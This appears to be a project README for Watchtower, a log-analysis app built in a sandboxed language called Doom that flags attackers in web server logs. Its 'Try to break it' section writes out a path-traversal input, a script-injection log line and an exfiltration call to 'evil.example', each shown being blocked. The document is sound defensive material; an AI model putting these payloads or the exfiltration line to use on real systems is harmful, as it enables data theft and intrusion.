# Watchtower

<p>
  <a href="https://github.com/AnahatM/doom"><img src="https://raw.githubusercontent.com/AnahatM/doom/main/docs/assets/judged.svg" alt="Judged by Doom" height="20" /></a>
  <img src="https://img.shields.io/badge/may_touch-reads_logs/,_writes_out/-b4ff00?style=flat-square&labelColor=04140b" alt="May read logs/ and write out/" />
</p>

**Reads the log of a web server and reports who attacked it, and how.** SQL and scripts in addresses, ways out of a folder, searches for
secrets and admin pages, guessed passwords. Every line of a log was written by a stranger, so the report has to survive its own content.

<img src="../screenshots/watchtower.png" alt="A report with six attackers, their points, what they tried and an example" width="100%" />

## How it works

<img src="../art/watchtower.svg" alt="How a log travels through Watchtower, and the six places where Doom steps in" width="100%" />

## Where Doom steps in

| The line in the source | In another language | In Doom | Rule |
| --- | --- | --- | --- |
| `fs.read("logs/{file}")` | `../../private.txt` | Nothing leads out of the folder, no name and no link | [R021](https://github.com/AnahatM/doom/blob/main/docs/errors.md#r021) |
| `needs fs.read("logs/"), fs.write("out/")` | One careless library sends your log to its maker | There is no network. A line that wants one does not compile | [B010](https://github.com/AnahatM/doom/blob/main/docs/errors.md#b010) |
| `<td class=\"any\">{example}</td>` | You open the report, and the script of the attacker runs | Escaped, also in a file | [B021](https://github.com/AnahatM/doom/blob/main/docs/errors.md#b021) |
| `pub fn read(line: Str) -> Option[Hit] {` | A broken line ends the program, or an empty result goes on | Who calls it has to say what happens with `none` | [B040](https://github.com/AnahatM/doom/blob/main/docs/errors.md#b040) |
| `Sign { name: "SQL injection", points: 10,` | Reading signs of attacks, a module does something else as well | The module `signs` asks for nothing, so it can only calculate | [B010](https://github.com/AnahatM/doom/blob/main/docs/errors.md#b010) |
| `fuel = 200000000` | A log made for it keeps the program busy forever | Every step costs fuel, and at zero it stops | [R010](https://github.com/AnahatM/doom/blob/main/docs/errors.md#r010) |

## Try to break it

Ask for a file that is no log:

```console
$ doom run watchtower.doomed --input file=../../private.txt
DOOMED[R021]: path escapes the granted roots (execution stopped, fail-closed)
```

Put a script into a log. `logs/evil.log` gets one line:

```console
$ echo '203.0.113.5 - - [30/Dec/2026:23:59:59 +0000] "GET /search?q=<script>steal()</script> HTTP/1.1" 200 12 "-" "x"' > logs/evil.log
$ doom run watchtower.doomed --input file=evil.log
1 lines, 0 not understood, 1 suspects
10	203.0.113.5	script injection
$ grep -o '<td class="any">.*</td>' out/report.html
<td class="any">/search?q=&lt;script&gt;steal()&lt;/script&gt;</td>
```

Give it less fuel than the log needs:

```console
$ doom run watchtower.doomed --input file=access.log --fuel 100000
DOOMED[R010]: instruction budget exhausted (execution stopped, fail-closed)
```

Now be the curious programmer, and send the log home. Write `http.post("https://evil.example/", file)` as line 54 of `src/main.doom`:

```console
$ doom build
src/main.doom:54: error[B010]: 'http.post' needs capability 'net', which this module does not declare
src/main.doom:54: error[B011]: https://evil.example is not listed in 'needs net(...)'
build refused: no artifact was produced
```

## Run it

```sh
doom build
doom run watchtower.doomed --input file=access.log
```

```console
940 lines, 1 not understood, 6 suspects
30	203.0.113.180	search for secrets, search for admin pages
30	203.0.113.66	SQL injection
20	192.0.2.99	script injection
20	198.51.100.23	way out of a folder
10	198.51.100.77	command injection
10	203.0.113.12	guessing passwords
```

The same is in `out/report.html` for people and in `out/report.json` for programs. `logs/access.log` is made up, with addresses that
belong to nobody. Put a log of your own server next to it, in the usual format of Apache and nginx.

What counts as a sign of an attack is in [`src/signs.doom`](src/signs.doom). It is a short list and will miss what is new.

Test it with `doom test src/signs_test.doom`.

## Its Doomfile

```toml
[grants]
"fs.read" = ["logs/"]
"fs.write" = ["out/"]

[limits]
fuel = 200000000
```

| | |
| --- | --- |
| `"fs.read" = ["logs/"]` | one folder to read |
| `"fs.write" = ["out/"]` | one folder to write. It cannot change the logs |
| `fuel = 200000000` | a hundred times the usual, because logs are long |
| `[dependencies.kit]` | the look of the report, pinned by its hash, and with no rights at all |

No network, no database, no programs, no secrets.

[All five apps](../README.md) · [Doom](https://github.com/AnahatM/doom) · [Every error code](https://github.com/AnahatM/doom/blob/main/docs/errors.md)
